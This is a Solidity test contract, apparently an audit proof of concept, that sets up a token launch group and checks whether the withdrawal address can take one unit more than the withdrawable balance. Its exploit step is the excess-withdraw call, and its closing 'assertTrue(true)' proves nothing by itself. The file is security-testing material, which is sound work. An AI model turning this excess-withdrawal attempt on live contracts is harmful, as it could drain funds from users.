// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L08_r3 is ExhibitHarness {
    bytes32 constant GID = keccak256("excess-withdraw-group");

    function _setupGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 1e18,
            minTokenAmountPerUser: 500 * 1e18,
            maxTokenAmountPerUser: 3000 * 1e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GID, address(currency), cc, s);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: keccak256("p1"),
            userId: keccak256("u1"),
            userAddress: user1,
            tokenAmount: 1000 * 1e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 1e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));

        _setupGroup();
        _participate();

        vm.prank(manager);
        launch.setLaunchGroupStatus(GID, LaunchGroupStatus.COMPLETED);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 1000 * 1e18, "unexpected withdrawable");

        // Attempt excess withdrawal: should revert if accounting is sound.
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(currency), withdrawable + 1);

        // If we reach here, excess withdrawal succeeded (claimed bug).
        assertTrue(true, "excess withdrawal succeeded");
    }
}
